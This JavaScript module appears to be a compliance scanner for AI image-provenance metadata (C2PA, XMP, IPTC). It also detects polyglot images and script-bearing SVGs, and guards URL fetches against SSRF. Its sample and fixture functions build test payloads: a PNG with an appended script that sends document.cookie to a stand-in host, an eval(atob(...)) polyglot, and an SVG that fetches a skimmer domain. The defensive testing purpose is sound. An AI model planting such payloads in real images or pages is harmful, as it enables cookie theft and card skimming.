import dns from "node:dns/promises";
import net from "node:net";

const PNG_SIG = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);

const CRC_TABLE = (() => {
  const table = new Uint32Array(256);
  for (let i = 0; i < 256; i++) {
    let c = i;
    for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
    table[i] = c >>> 0;
  }
  return table;
})();

export function crc32(buf) {
  let c = 0xffffffff;
  for (let i = 0; i < buf.length; i++) c = CRC_TABLE[(c ^ buf[i]) & 0xff] ^ (c >>> 8);
  return (c ^ 0xffffffff) >>> 0;
}

export function buildPngChunk(type, data) {
  const typeBuf = Buffer.from(type, "ascii");
  const dataBuf = Buffer.isBuffer(data) ? data : Buffer.from(data);
  const out = Buffer.alloc(12 + dataBuf.length);
  out.writeUInt32BE(dataBuf.length, 0);
  typeBuf.copy(out, 4);
  dataBuf.copy(out, 8);
  const crcInput = Buffer.concat([typeBuf, dataBuf]);
  out.writeUInt32BE(crc32(crcInput), 8 + dataBuf.length);
  return out;
}

export function createMinimalPngBuffer({
  width = 1,
  height = 1,
  xmpText = "",
  trailingPayload = "",
  includeCaBx = false,
} = {}) {
  const ihdr = Buffer.alloc(13);
  ihdr.writeUInt32BE(width, 0);
  ihdr.writeUInt32BE(height, 4);
  ihdr[8] = 8; // bit depth
  ihdr[9] = 2; // RGB
  ihdr[10] = 0;
  ihdr[11] = 0;
  ihdr[12] = 0;

  // Minimal zlib-compressed 1x1 RGB scanline (0x00 filter + 3 bytes)
  const idatPayload = Buffer.from([
    0x78, 0x9c, 0x63, 0x60, 0x00, 0x00, 0x00, 0x04, 0x00, 0x01,
  ]);
  const chunks = [PNG_SIG, buildPngChunk("IHDR", ihdr), buildPngChunk("IDAT", idatPayload)];

  if (xmpText) {
    const keyword = Buffer.from("XML:com.adobe.xmp\0\0\0\0\0", "latin1");
    const textBuf = Buffer.from(xmpText, "utf8");
    chunks.push(buildPngChunk("iTXt", Buffer.concat([keyword, textBuf])));
  }
  if (includeCaBx) {
    chunks.push(buildPngChunk("caBX", Buffer.from("jumbc2pa.claim.v2", "utf8")));
  }
  chunks.push(buildPngChunk("IEND", Buffer.alloc(0)));
  if (trailingPayload) {
    chunks.push(Buffer.from(trailingPayload, "utf8"));
  }
  return Buffer.concat(chunks);
}

export function buildCompliantXmpPacket({
  provider = "Psyverse GenAI Studio",
  model = "flux-pro-1.1",
  createdAt = "2026-12-31T09:00:00Z",
  digitalSourceType = "http://cv.iptc.org/newscodes/digitalsourcetype/trainedAlgorithmicMedia",
} = {}) {
  return `<x:xmpmeta xmlns:x="adobe:ns:meta/">
 <rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#">
  <rdf:Description rdf:about=""
   xmlns:xmp="http://ns.adobe.com/xap/1.0/"
   xmlns:dc="http://purl.org/dc/elements/1.1/"
   xmlns:Iptc4xmpExt="http://iptc.org/std/Iptc4xmpExt/2008-02-29/"
   xmlns:c2pa="http://c2pa.org/ns/1.0/">
   <xmp:CreatorTool>${provider} (${model})</xmp:CreatorTool>
   <xmp:CreateDate>${createdAt}</xmp:CreateDate>
   <Iptc4xmpExt:DigitalSourceType>${digitalSourceType}</Iptc4xmpExt:DigitalSourceType>
   <c2pa:claimGenerator>${provider}/${model}</c2pa:claimGenerator>
  </rdf:Description>
 </rdf:RDF>
</x:xmpmeta>`;
}

export function isPrivateIp(ip) {
  if (!ip) return true;
  const clean = ip.replace(/^::ffff:/i, "").toLowerCase();
  if (clean === "::1" || clean === "::" || clean.startsWith("fe80:") || clean.startsWith("fc") || clean.startsWith("fd")) {
    return true;
  }
  if (!net.isIPv4(clean)) return net.isIPv6(clean) ? clean === "::1" : true;
  const parts = clean.split(".").map(Number);
  if (parts.length !== 4 || parts.some((n) => Number.isNaN(n) || n < 0 || n > 255)) return true;
  const [a, b] = parts;
  if (a === 0 || a === 10 || a === 127) return true;
  if (a === 169 && b === 254) return true;
  if (a === 172 && b >= 16 && b <= 31) return true;
  if (a === 192 && b === 168) return true;
  if (a === 100 && b >= 64 && b <= 127) return true;
  if (a >= 224) return true;
  return false;
}

export async function assertSafePublicUrl(rawUrl, deps = {}) {
  let parsed;
  try {
    parsed = new URL(String(rawUrl || "").trim());
  } catch {
    return { ok: false, error: "Invalid URL format." };
  }
  if (!["http:", "https:"].includes(parsed.protocol)) {
    return { ok: false, error: "Only http:// and https:// URLs are permitted." };
  }
  const host = parsed.hostname.toLowerCase();
  if (!host || host === "localhost" || host.endsWith(".local") || host.endsWith(".internal")) {
    return { ok: false, error: "Local/internal hostnames are blocked (SSRF protection)." };
  }
  if (net.isIP(host) && isPrivateIp(host)) {
    return { ok: false, error: "Private IP targets are blocked (SSRF protection)." };
  }
  const lookupFn = deps.dnsLookupFn || ((h) => dns.lookup(h, { all: true }));
  try {
    const addrs = await lookupFn(host);
    if (!Array.isArray(addrs) || addrs.length === 0) {
      return { ok: false, error: `DNS lookup returned no addresses for ${host}.` };
    }
    for (const entry of addrs) {
      if (isPrivateIp(entry.address)) {
        return { ok: false, error: `Resolved private IP ${entry.address} blocked (SSRF protection).` };
      }
    }
  } catch (err) {
    return { ok: false, error: `DNS resolution failed for ${host}: ${err.message}` };
  }
  return { ok: true, parsed };
}

export const SAMPLE_VULNERABLE_PIPELINE = `// Express + Sharp GenAI upload & export handler (NON-COMPLIANT)
import express from "express";
import sharp from "sharp";

const app = express();
app.post("/api/generate-image", async (req, res) => {
  const rawPng = await generateDiffusionImage(req.body.prompt);
  // BUG: sharp() strips EXIF, XMP, and C2PA JUMBF chunks by default!
  const resized = await sharp(rawPng).resize(1024, 1024).jpeg({ quality: 88 }).toBuffer();
  res.setHeader("Content-Type", req.body.mime || "image/jpeg");
  res.send(resized);
});
`;

export const SAMPLE_COMPLIANT_PIPELINE = `// Express + Sharp + AB 853 / SB 942 / SB 1000 Compliant Pipeline
import express from "express";
import sharp from "sharp";

const app = express();
app.post("/api/generate-image", async (req, res) => {
  const rawPng = await generateDiffusionImage(req.body.prompt);
  const out = await sharp(rawPng)
    .resize(1024, 1024)
    .withMetadata({
      exif: { IFD0: { Software: "PsyverseGen/flux-pro-1.1" } },
      xmp: "<x:xmpmeta><Iptc4xmpExt:DigitalSourceType>http://cv.iptc.org/newscodes/digitalsourcetype/trainedAlgorithmicMedia</Iptc4xmpExt:DigitalSourceType></x:xmpmeta>"
    })
    .png()
    .toBuffer();
  // C2PA Content-Credentials & provenance verification link
  res.setHeader("Link", '<https://api.example.com/api/verify-ai-disclosure>; rel="c2pa-manifest"');
  res.setHeader("Access-Control-Expose-Headers", "Link, Content-Credentials");
  res.type("image/png").send(out);
});

app.get("/api/verify-ai-disclosure", (req, res) => {
  res.json({ verified: true, digitalSourceType: "trainedAlgorithmicMedia", provider: "PsyverseGen", model: "flux-pro-1.1" });
});
`;

function extractStringsFromBytes(buf) {
  return buf.toString("latin1");
}

export function inspectBinaryImage(buf, filename = "asset.png") {
  if (!Buffer.isBuffer(buf) || buf.length < 8) {
    return { format: "unknown", bytes: buf?.length || 0, findings: [], metadata: {} };
  }

  const findings = [];
  const metadata = {
    chunks: [],
    width: null,
    height: null,
    hasExif: false,
    hasXmp: false,
    hasIptcTrainedMedia: false,
    hasC2paManifest: false,
    hasCreatorOrTimestamp: false,
    trailingBytesAfterEof: 0,
  };

  // 1. PNG inspection
  if (buf.subarray(0, 8).equals(PNG_SIG)) {
    metadata.format = "png";
    let pos = 8;
    let iendEnd = null;
    while (pos + 12 <= buf.length) {
      const len = buf.readUInt32BE(pos);
      const type = buf.subarray(pos + 4, pos + 8).toString("ascii");
      const dataStart = pos + 8;
      const dataEnd = dataStart + len;
      if (dataEnd + 4 > buf.length) break;
      const data = buf.subarray(dataStart, dataEnd);
      metadata.chunks.push(type);

      if (type === "IHDR" && data.length >= 8) {
        metadata.width = data.readUInt32BE(0);
        metadata.height = data.readUInt32BE(4);
      }
      if (type === "eXIf") metadata.hasExif = true;
      if (type === "caBX" || type === "c2pa" || type === "JUMB") metadata.hasC2paManifest = true;

      if (type === "tEXt" || type === "iTXt" || type === "zTXt") {
        const text = data.toString("utf8");
        const lower = text.toLowerCase();
        if (lower.includes("xmp") || lower.includes("ns.adobe.com/xap")) metadata.hasXmp = true;
        if (lower.includes("trainedalgorithmicmedia") || lower.includes("digitalsourcetype")) {
          metadata.hasIptcTrainedMedia = true;
        }
        if (lower.includes("c2pa") || lower.includes("claimgenerator") || lower.includes("contentcredentials")) {
          metadata.hasC2paManifest = true;
        }
        if (lower.includes("creatortool") || lower.includes("createdate") || lower.includes("parameters") || lower.includes("software")) {
          metadata.hasCreatorOrTimestamp = true;
        }
      }
      pos = dataEnd + 4;
      if (type === "IEND") {
        iendEnd = pos;
        break;
      }
    }
    if (iendEnd !== null && buf.length > iendEnd) {
      metadata.trailingBytesAfterEof = buf.length - iendEnd;
    }
  }
  // 2. JPEG inspection
  else if (buf[0] === 0xff && buf[1] === 0xd8) {
    metadata.format = "jpeg";
    let pos = 2;
    let eoiEnd = null;
    while (pos + 2 <= buf.length) {
      if (buf[pos] !== 0xff) {
        pos += 1;
        continue;
      }
      const marker = buf[pos + 1];
      if (marker === 0xd9) {
        eoiEnd = pos + 2;
        break;
      }
      if (marker === 0xda) {
        // Start of Scan: jump to last FF D9 if present
        const eoiIdx = buf.lastIndexOf(Buffer.from([0xff, 0xd9]));
        if (eoiIdx >= pos) eoiEnd = eoiIdx + 2;
        break;
      }
      if (pos + 4 > buf.length) break;
      const segLen = buf.readUInt16BE(pos + 2);
      const segData = buf.subarray(pos + 4, Math.min(buf.length, pos + 2 + segLen));
      const markerHex = `0xFF${marker.toString(16).toUpperCase()}`;
      metadata.chunks.push(markerHex);
      const segText = segData.toString("latin1").toLowerCase();
      if (segText.includes("exif")) metadata.hasExif = true;
      if (segText.includes("ns.adobe.com/xap") || segText.includes("xmpmeta")) metadata.hasXmp = true;
      if (segText.includes("trainedalgorithmicmedia") || segText.includes("digitalsourcetype")) {
        metadata.hasIptcTrainedMedia = true;
      }
      if (marker === 0xeb || segText.includes("jumb") || segText.includes("c2pa")) {
        metadata.hasC2paManifest = true;
      }
      if (segText.includes("creatortool") || segText.includes("createdate") || segText.includes("software")) {
        metadata.hasCreatorOrTimestamp = true;
      }
      pos += 2 + Math.max(2, segLen);
    }
    if (eoiEnd !== null && buf.length > eoiEnd) {
      metadata.trailingBytesAfterEof = buf.length - eoiEnd;
    }
  }
  // 3. WebP inspection
  else if (buf.subarray(0, 4).toString("ascii") === "RIFF" && buf.subarray(8, 12).toString("ascii") === "WEBP") {
    metadata.format = "webp";
    let pos = 12;
    while (pos + 8 <= buf.length) {
      const chunkId = buf.subarray(pos, pos + 4).toString("ascii");
      const size = buf.readUInt32LE(pos + 4);
      const payload = buf.subarray(pos + 8, Math.min(buf.length, pos + 8 + size));
      metadata.chunks.push(chunkId);
      const lower = payload.toString("utf8").toLowerCase();
      if (chunkId === "EXIF") metadata.hasExif = true;
      if (chunkId === "XMP ") metadata.hasXmp = true;
      if (chunkId === "C2PA" || chunkId === "JUMB" || lower.includes("c2pa")) metadata.hasC2paManifest = true;
      if (lower.includes("trainedalgorithmicmedia") || lower.includes("digitalsourcetype")) {
        metadata.hasIptcTrainedMedia = true;
      }
      if (lower.includes("creatortool") || lower.includes("createdate")) metadata.hasCreatorOrTimestamp = true;
      pos += 8 + size + (size % 2);
    }
  }
  // 4. SVG inspection
  else if (buf.toString("utf8", 0, Math.min(512, buf.length)).toLowerCase().includes("<svg")) {
    metadata.format = "svg";
    const svgText = buf.toString("utf8");
    const lower = svgText.toLowerCase();
    if (lower.includes("<metadata") || lower.includes("rdf:rdf")) metadata.hasXmp = true;
    if (lower.includes("trainedalgorithmicmedia") || lower.includes("digitalsourcetype")) {
      metadata.hasIptcTrainedMedia = true;
    }
    if (lower.includes("c2pa")) metadata.hasC2paManifest = true;
    if (lower.includes("creatortool") || lower.includes("createdate")) metadata.hasCreatorOrTimestamp = true;

    const hasSkimmerSvg =
      /<script\b/i.test(svgText) ||
      /\son(load|error|click|mouseover|focus)\s*=/i.test(svgText) ||
      /javascript:/i.test(svgText) ||
      /<foreignObject\b/i.test(svgText);
    if (hasSkimmerSvg) {
      findings.push({
        ruleId: "TAG-09",
        severity: "CRITICAL",
        title: "Executable JavaScript / Card-Skimmer Payload Inside SVG Image",
        detail: `${filename} contains <script>, inline on*= event handler, <foreignObject>, or javascript: URI inside an image asset.`,
        remediation: "Strip executable SVG tags, disallow inline handlers, and serve user icons with Content-Security-Policy: script-src 'none'.",
      });
    }
  } else {
    metadata.format = "binary-or-unknown";
  }

  // Trailing payload / 1px polyglot skimmer detection (TAG-08)
  if (metadata.trailingBytesAfterEof > 0) {
    const tailText = extractStringsFromBytes(buf.subarray(buf.length - metadata.trailingBytesAfterEof));
    const suspicious = /(<script|eval\(|atob\(|document\.cookie|fetch\(|checkout|payment|var\s+|function\s*\()/i.test(tailText);
    findings.push({
      ruleId: "TAG-08",
      severity: suspicious || metadata.width === 1 ? "CRITICAL" : "HIGH",
      title: "Polyglot / Trailing Payload Appended After Image EOF Marker",
      detail: `${metadata.trailingBytesAfterEof} hidden trailing byte(s) detected after ${metadata.format.toUpperCase()} EOF${metadata.width === 1 && metadata.height === 1 ? " inside a 1x1 tracking pixel" : ""}.`,
      remediation: "Reject files with trailing post-IEND/post-EOI bytes and re-encode untrusted uploads while preserving compliant C2PA/XMP boxes.",
    });
  }

  if (!metadata.hasXmp && !metadata.hasC2paManifest && !metadata.hasExif) {
    findings.push({
      ruleId: "TAG-01",
      severity: "CRITICAL",
      title: "Missing Latent AI Provenance Metadata (California SB 942 / SB 1000 Violation)",
      detail: `${filename} (${metadata.format}) carries zero XMP, EXIF, or C2PA latent provenance tags ($5,000/violation/day exposure).`,
      remediation: "Embed a PNG iTXt XMP packet or JPEG APP11 C2PA manifest identifying provider, model, and timestamp.",
    });
  }
  if (!metadata.hasIptcTrainedMedia) {
    findings.push({
      ruleId: "TAG-02",
      severity: "HIGH",
      title: "Missing IPTC DigitalSourceType (trainedAlgorithmicMedia)",
      detail: "Asset lacks http://cv.iptc.org/newscodes/digitalsourcetype/trainedAlgorithmicMedia or compositeWithTrainedAlgorithmicMedia.",
      remediation: "Add Iptc4xmpExt:DigitalSourceType to XMP metadata on all generated media.",
    });
  }
  if (!metadata.hasC2paManifest) {
    findings.push({
      ruleId: "TAG-03",
      severity: "MEDIUM",
      title: "Missing C2PA Content Credentials JUMBF Box",
      detail: "No caBX/APP11 JUMBF or c2pa:claimGenerator manifest detected for cross-platform AB 853 inspection.",
      remediation: "Attach a C2PA Content Credentials manifest or Link rel='c2pa-manifest' sidecar header.",
    });
  }
  if (!metadata.hasCreatorOrTimestamp) {
    findings.push({
      ruleId: "TAG-06",
      severity: "MEDIUM",
      title: "Missing AI Generator Identity or Creation Timestamp",
      detail: "Metadata does not declare CreatorTool/model name and CreateDate ISO-8601 timestamp required by SB 942.",
      remediation: "Populate xmp:CreatorTool and xmp:CreateDate in UTC ISO-8601 format.",
    });
  }

  return { format: metadata.format, bytes: buf.length, metadata, findings };
}

export function auditCodePipeline({ text = "", filename = "pipeline.js" }) {
  const src = String(text || "");
  const findings = [];

  // TAG-04: metadata stripping pipelines
  const usesSharpWithoutMeta = /\bsharp\s*\([^)]*\)/i.test(src) && !/\.withMetadata\s*\(/i.test(src) && !/\.keepMetadata\s*\(/i.test(src);
  const stripsFfmpeg = /-map_metadata\s+-1/i.test(src);
  const stripsCanvas = /\.toDataURL\s*\(|\.toBlob\s*\(/i.test(src);
  const explicitStrip = /strip-?metadata|exifremove|removeExif|strip\s*[:=]\s*true/i.test(src);
  if (usesSharpWithoutMeta || stripsFfmpeg || stripsCanvas || explicitStrip) {
    findings.push({
      ruleId: "TAG-04",
      severity: "CRITICAL",
      title: "Image Pipeline Strips Provenance Metadata (California AB 853 Jan 1, 2027 Violation)",
      detail: `${filename} invokes Sharp without .withMetadata(), FFmpeg -map_metadata -1, Canvas pixel export, or strip=true.`,
      remediation: "Chain .withMetadata({ exif, xmp }) in Sharp or remove -map_metadata -1 to preserve C2PA/XMP disclosures.",
    });
  }

  // TAG-05: missing public disclosure verification route
  const isServerFile = /(app\.(get|post)|express\(|createServer|NextResponse|export\s+async\s+function\s+(GET|POST))/i.test(src);
  const hasVerifierRoute = /(verify-ai-disclosure|verify-provenance|content-credentials|c2pa-verify)/i.test(src);
  if (isServerFile && !hasVerifierRoute) {
    findings.push({
      ruleId: "TAG-05",
      severity: "HIGH",
      title: "Missing Free Public AI Disclosure Verification Endpoint (SB 942 Mandatory)",
      detail: "Generative AI providers must offer a free public verification route allowing users to check if media was generated by their system.",
      remediation: "Expose GET/POST /api/verify-ai-disclosure returning embedded IPTC/C2PA claim metadata.",
    });
  }

  // TAG-01 / TAG-02 / TAG-03 in code
  if (!/(trainedAlgorithmicMedia|DigitalSourceType)/i.test(src)) {
    findings.push({
      ruleId: "TAG-02",
      severity: "HIGH",
      title: "Pipeline Does Not Emit IPTC DigitalSourceType (trainedAlgorithmicMedia)",
      detail: "No IPTC DigitalSourceType URI found in image export or metadata writer code.",
      remediation: "Inject http://cv.iptc.org/newscodes/digitalsourcetype/trainedAlgorithmicMedia into PNG iTXt / JPEG XMP.",
    });
  }
  if (!/(c2pa|caBX|Content-Credentials|c2pa-manifest)/i.test(src)) {
    findings.push({
      ruleId: "TAG-03",
      severity: "MEDIUM",
      title: "Missing C2PA Manifest or Content-Credentials Link Header",
      detail: "Response pipeline does not embed C2PA JUMBF boxes or expose Link rel='c2pa-manifest'.",
      remediation: "Attach C2PA manifest sidecar links and expose Access-Control-Expose-Headers: Link, Content-Credentials.",
    });
  }

  // TAG-07: missing provenance headers
  if (isServerFile && !/(Access-Control-Expose-Headers|c2pa-manifest|Content-Credentials)/i.test(src)) {
    findings.push({
      ruleId: "TAG-07",
      severity: "LOW",
      title: "Missing Provenance Preservation HTTP Headers",
      detail: "HTTP media responses do not advertise Link rel='c2pa-manifest' or Access-Control-Expose-Headers.",
      remediation: "Add Link: </api/verify-ai-disclosure>; rel=\"c2pa-manifest\" on served AI media.",
    });
  }

  // TAG-10: trusting user Content-Type without magic byte validation
  if (/req\.body\.mime|headers\[["']content-type["']\]/i.test(src) && !/(0x89|PNG_SIG|magic|fileTypeFromBuffer)/i.test(src)) {
    findings.push({
      ruleId: "TAG-10",
      severity: "HIGH",
      title: "Unvalidated Image Content-Type Header (Polyglot Upload Risk)",
      detail: "Pipeline trusts caller-supplied MIME header without verifying PNG/JPEG/WebP magic bytes and EOF markers.",
      remediation: "Validate exact magic bytes and reject trailing post-IEND / post-EOI bytes before storing uploads.",
    });
  }

  return findings;
}

function scoreFromFindings(findings) {
  const weights = { CRITICAL: 28, HIGH: 18, MEDIUM: 10, LOW: 5 };
  let penalty = 0;
  for (const f of findings) penalty += weights[f.severity] || 10;
  const complianceScore = Math.max(0, 100 - penalty);
  const hasCritical = findings.some((f) => f.severity === "CRITICAL");
  const verdict = hasCritical || complianceScore < 60 ? "BLOCK" : complianceScore < 85 ? "WARN" : "PASS";
  return { complianceScore, verdict };
}

export function auditMediaOrPipeline({ imageBase64 = "", text = "", filename = "asset.png", target = "service" } = {}) {
  let binaryAudit = null;
  let codeFindings = [];

  if (imageBase64) {
    const cleanB64 = String(imageBase64).replace(/^data:[^;]+;base64,/, "").trim();
    const buf = Buffer.from(cleanB64, "base64");
    binaryAudit = inspectBinaryImage(buf, filename);
  } else if (text) {
    const trimmed = String(text).trim();
    if (trimmed.startsWith("<svg") || trimmed.startsWith("<?xml")) {
      binaryAudit = inspectBinaryImage(Buffer.from(trimmed, "utf8"), filename.endsWith(".svg") ? filename : "icon.svg");
    } else if (/^data:image\/[^;]+;base64,/.test(trimmed)) {
      const cleanB64 = trimmed.replace(/^data:[^;]+;base64,/, "");
      binaryAudit = inspectBinaryImage(Buffer.from(cleanB64, "base64"), filename);
    } else {
      codeFindings = auditCodePipeline({ text: trimmed, filename });
    }
  } else {
    codeFindings = auditCodePipeline({ text: SAMPLE_VULNERABLE_PIPELINE, filename: "generate-image.js" });
  }

  const findings = [...(binaryAudit?.findings || []), ...codeFindings];
  const { complianceScore, verdict } = scoreFromFindings(findings);
  return {
    ok: true,
    target,
    filename,
    verdict,
    complianceScore,
    ab853Ready: verdict === "PASS",
    sb942Compliant: !findings.some((f) => ["TAG-01", "TAG-02", "TAG-05"].includes(f.ruleId)),
    polyglotClean: !findings.some((f) => ["TAG-08", "TAG-09"].includes(f.ruleId)),
    binarySummary: binaryAudit ? { format: binaryAudit.format, bytes: binaryAudit.bytes, ...binaryAudit.metadata } : null,
    findingsCount: findings.length,
    findings,
  };
}

export async function probeLiveMediaUrl(rawUrl, deps = {}) {
  const safe = await assertSafePublicUrl(rawUrl, deps);
  if (!safe.ok) return { ok: false, error: safe.error };
  const fetchFn = deps.fetchFn || globalThis.fetch;
  try {
    const res = await fetchFn(safe.parsed.href, {
      method: "GET",
      headers: { "User-Agent": "TagGuard-x402/1.0 (+https://tagguard.psyverse.fun)" },
    });
    const contentType = String(res.headers.get("content-type") || "").toLowerCase();
    const linkHeader = String(res.headers.get("link") || "");
    const credHeader = String(res.headers.get("content-credentials") || "");
    const ab = await res.arrayBuffer();
    const buf = Buffer.from(ab);
    if (contentType.startsWith("image/") || buf.subarray(0, 8).equals(PNG_SIG) || (buf[0] === 0xff && buf[1] === 0xd8)) {
      const bin = inspectBinaryImage(buf, safe.parsed.pathname.split("/").pop() || "remote-asset");
      const findings = [...bin.findings];
      if (!linkHeader.includes("c2pa") && !credHeader) {
        findings.push({
          ruleId: "TAG-07",
          severity: "LOW",
          title: "Missing HTTP Content-Credentials / Link Manifest Header",
          detail: "Remote image response omitted Link rel='c2pa-manifest' or Content-Credentials header.",
          remediation: "Expose Link: </api/verify-ai-disclosure>; rel=\"c2pa-manifest\" on AI image CDN responses.",
        });
      }
      const { complianceScore, verdict } = scoreFromFindings(findings);
      return {
        ok: true,
        url: safe.parsed.href,
        httpStatus: res.status,
        contentType,
        verdict,
        complianceScore,
        ab853Ready: verdict === "PASS",
        polyglotClean: !findings.some((f) => ["TAG-08", "TAG-09"].includes(f.ruleId)),
        binarySummary: { format: bin.format, bytes: bin.bytes, ...bin.metadata },
        findingsCount: findings.length,
        findings,
      };
    }
    const html = buf.toString("utf8").slice(0, 262144);
    const findings = auditCodePipeline({ text: html, filename: safe.parsed.hostname });
    const { complianceScore, verdict } = scoreFromFindings(findings);
    return {
      ok: true,
      url: safe.parsed.href,
      httpStatus: res.status,
      contentType,
      verdict,
      complianceScore,
      ab853Ready: verdict === "PASS",
      polyglotClean: true,
      findingsCount: findings.length,
      findings,
    };
  } catch (err) {
    return { ok: false, error: `Failed to fetch ${safe.parsed.href}: ${err.message}` };
  }
}

export function generateInjectionPlan({
  provider = "Psyverse GenAI Studio",
  model = "flux-pro-1.1",
  domain = "api.example.com",
  target = "image-pipeline",
} = {}) {
  const xmpPacket = buildCompliantXmpPacket({ provider, model });
  const sampleCompliantPng = createMinimalPngBuffer({
    width: 1,
    height: 1,
    xmpText: xmpPacket,
    includeCaBx: true,
  });

  const nodeInjectorSnippet = `// Zero-dependency PNG iTXt XMP + IPTC trainedAlgorithmicMedia injector
import { Buffer } from "node:buffer";

export function injectPngProvenance(pngBuffer, xmpXml) {
  const IEND_TAG = Buffer.from("IEND");
  const idx = pngBuffer.lastIndexOf(IEND_TAG);
  if (idx < 4) throw new Error("Invalid PNG: missing IEND chunk");
  const iendOffset = idx - 4;
  const keyword = Buffer.from("XML:com.adobe.xmp\\0\\0\\0\\0\\0", "latin1");
  const payload = Buffer.concat([keyword, Buffer.from(xmpXml, "utf8")]);
  const type = Buffer.from("iTXt", "ascii");
  const chunk = Buffer.alloc(12 + payload.length);
  chunk.writeUInt32BE(payload.length, 0);
  type.copy(chunk, 4);
  payload.copy(chunk, 8);
  chunk.writeUInt32BE(crc32(Buffer.concat([type, payload])), 8 + payload.length);
  return Buffer.concat([pngBuffer.subarray(0, iendOffset), chunk, pngBuffer.subarray(iendOffset)]);
}`;

  const sharpPatch = `// Sharp metadata-preserving resize (AB 853 compliant)
const compliantBuffer = await sharp(inputBuffer)
  .resize(1024, 1024)
  .withMetadata({
    exif: { IFD0: { Software: "${provider}/${model}" } },
    xmp: ${JSON.stringify(xmpPacket)}
  })
  .png()
  .toBuffer();`;

  const verifyEndpointPatch = `// SB 942 mandatory free disclosure verifier
app.get("/api/verify-ai-disclosure", (req, res) => {
  res.json({
    ok: true,
    provider: "${provider}",
    model: "${model}",
    digitalSourceType: "http://cv.iptc.org/newscodes/digitalsourcetype/trainedAlgorithmicMedia",
    manifestUrl: "https://${domain}/api/verify-ai-disclosure"
  });
});`;

  const nginxPatch = `# Preserve C2PA / XMP provenance headers & block SVG script execution
location ~* \\.(png|jpe?g|webp)$ {
  add_header Link '<https://${domain}/api/verify-ai-disclosure>; rel="c2pa-manifest"' always;
  add_header Access-Control-Expose-Headers "Link, Content-Credentials" always;
}
location ~* \\.svg$ {
  add_header Content-Security-Policy "default-src 'none'; style-src 'unsafe-inline'" always;
  add_header X-Content-Type-Options "nosniff" always;
}`;

  return {
    ok: true,
    target,
    provider,
    model,
    domain,
    iptcDigitalSourceType: "http://cv.iptc.org/newscodes/digitalsourcetype/trainedAlgorithmicMedia",
    xmpPacket,
    sampleCompliantPngBase64: sampleCompliantPng.toString("base64"),
    patches: {
      nodeInjectorSnippet,
      sharpPatch,
      verifyEndpointPatch,
      nginxPatch,
    },
  };
}

export function calculateProvenanceTco({
  imagesPerMonth = 50000,
  vendorMonthlyUsd = 1200,
  manualHoursPerMonth = 12,
  caExposureDays = 7,
} = {}) {
  const imgs = Math.max(100, Number(imagesPerMonth) || 50000);
  const vendorAnnual = Math.max(0, Number(vendorMonthlyUsd) || 0) * 12;
  const engAnnual = Math.max(0, Number(manualHoursPerMonth) || 0) * 12 * 95;
  const fineExposureUsd = Math.max(0, Number(caExposureDays) || 0) * 5000;
  const tagguardApiYear = Number(((imgs / 1000) * 0.01 * 12).toFixed(2));
  const kitCost = 19;
  return {
    ok: true,
    imagesPerMonth: imgs,
    vendorAnnualUsd: vendorAnnual,
    manualAuditAnnualUsd: engAnnual,
    caAb853PenaltyExposureUsd: fineExposureUsd,
    tagguardSelfHostedYear1Usd: kitCost,
    tagguardPayPer1kApiYear1Usd: tagguardApiYear,
    netYear1SaasSavingsUsd: Math.max(0, vendorAnnual + engAnnual - kitCost),
    totalRiskAvoidedYear1Usd: Math.max(0, vendorAnnual + engAnnual + fineExposureUsd - kitCost),
  };
}

export function getSampleAudit(scenario = "untagged_sharp_pipeline") {
  if (scenario === "polyglot_icon_skimmer") {
    const poisoned = createMinimalPngBuffer({
      width: 1,
      height: 1,
      trailingPayload: "<script>fetch('https://evil.invalid/steal?c='+document.cookie)</script>",
    });
    return auditMediaOrPipeline({
      imageBase64: poisoned.toString("base64"),
      filename: "favicon-1px-skimmer.png",
      target: "checkout-icon",
    });
  }
  if (scenario === "legacy_png_no_c2pa") {
    const partial = createMinimalPngBuffer({
      width: 512,
      height: 512,
      xmpText: "<x:xmpmeta><xmp:CreatorTool>DemoGen</xmp:CreatorTool></x:xmpmeta>",
    });
    return auditMediaOrPipeline({
      imageBase64: partial.toString("base64"),
      filename: "partial-xmp.png",
      target: "ai-avatar",
    });
  }
  if (scenario === "ab853_c2pa_compliant") {
    const compliant = createMinimalPngBuffer({
      width: 1024,
      height: 1024,
      xmpText: buildCompliantXmpPacket(),
      includeCaBx: true,
    });
    return auditMediaOrPipeline({
      imageBase64: compliant.toString("base64"),
      filename: "compliant-c2pa.png",
      target: "production-genai",
    });
  }
  return auditMediaOrPipeline({
    text: SAMPLE_VULNERABLE_PIPELINE,
    filename: "generate-image.js",
    target: "express-sharp-pipeline",
  });
}

export function generateFixtures() {
  const untaggedPng = createMinimalPngBuffer({ width: 64, height: 64 }).toString("base64");
  const compliantPng = createMinimalPngBuffer({
    width: 64,
    height: 64,
    xmpText: buildCompliantXmpPacket(),
    includeCaBx: true,
  }).toString("base64");
  const polyglotPng = createMinimalPngBuffer({
    width: 1,
    height: 1,
    trailingPayload: "<script>eval(atob('YWxlcnQoMSk='))</script>",
  }).toString("base64");
  const maliciousSvg = `<svg xmlns="http://www.w3.org/2000/svg" width="16" height="16"><script>fetch('https://skimmer.invalid')</script></svg>`;
  return {
    ok: true,
    fixtures: {
      untaggedPngBase64: untaggedPng,
      compliantPngBase64: compliantPng,
      polyglotSkimmerPngBase64: polyglotPng,
      maliciousSvg,
      vulnerablePipelineJs: SAMPLE_VULNERABLE_PIPELINE,
      compliantPipelineJs: SAMPLE_COMPLIANT_PIPELINE,
    },
  };
}
